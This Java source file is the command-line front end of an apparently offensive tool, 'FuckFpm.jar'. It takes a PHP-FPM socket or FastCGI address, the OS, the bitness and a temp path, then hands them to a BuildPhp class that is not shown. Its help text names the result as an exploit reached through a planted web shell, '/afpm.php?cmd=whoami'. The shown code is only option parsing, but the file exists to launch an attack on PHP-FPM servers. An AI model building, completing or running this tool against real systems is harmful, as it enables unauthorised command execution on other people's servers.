package com.fpm;
import org.apache.commons.cli.*;

public class Main {

    public static void main(String[] args) {
        // 创建选项
        Options options = new Options();

        // 帮助选项
        options.addOption(Option.builder("q")
                .longOpt("help")
                .desc("显示帮助信息")
                .build());

        // 必需选项 - OS类型
        options.addOption(Option.builder("o")
                .longOpt("os")
                .hasArg()
                .required()  // 标记为必需参数
                .desc("操作系统类型 (linux 或 win)")
                .build());
        options.addOption(Option.builder("h")
                .longOpt("host")
                .hasArg()
                .required()  // 标记为必需参数
                .desc("host (unix:///tmp/php-cgi-70.sock 或 127.0.0.1:9000)")
                .build());
        // 必需选项 - 位数
        options.addOption(Option.builder("b")
                .longOpt("bin")
                .hasArg()
                .required()  // 标记为必需参数
                .desc("位数 (86 或 64)")
                .build());

        // 必需选项 - 路径
        options.addOption(Option.builder("p")
                .longOpt("path")
                .hasArg()
                .required()  // 标记为必需参数
                .desc("临时文件路径")
                .build());

        CommandLineParser parser = new DefaultParser();
        try {
            // 如果有帮助选项，直接显示帮助
            if (args.length > 0 && ("-q".equals(args[0]) || "--help".equals(args[0]))) {
                printHelp(options);
                return;
            }

            // 解析命令行，会自动检查必需参数
            CommandLine cmd = parser.parse(options, args);
            String os = cmd.getOptionValue("os");
            String bin = cmd.getOptionValue("bin");
            String path = cmd.getOptionValue("path");
            String host = cmd.getOptionValue("host");
            BuildPhp bphp = new BuildPhp(os,bin,path,host);
            bphp.build();
        } catch (MissingOptionException e) {
            // 处理缺少必需参数的情况
            System.err.println("错误: 缺少必需参数!");
            System.err.println("缺少的参数: " + e.getMissingOptions());
            System.err.println();
            printHelp(options);
        } catch (ParseException e) {
            // 处理其他解析错误
            System.err.println("解析错误: " + e.getMessage());
            System.err.println();
            printHelp(options);
        }
    }

    private static void printHelp(Options options) {
        HelpFormatter formatter = new HelpFormatter();
        formatter.setWidth(100);
        formatter.printHelp("Main",
                "程序说明：这是一个命令行工具，需要提供以下必需参数：\n",
                options,
                "\n使用示例：Java -jar FuckFpm.jar -b 64 -h 'unix:///tmp/php-cgi-70.sock' -o linux -p '/tmp/'\n" +
                        "利用：/afpm.php?cmd=whoami",
                true);
    }
}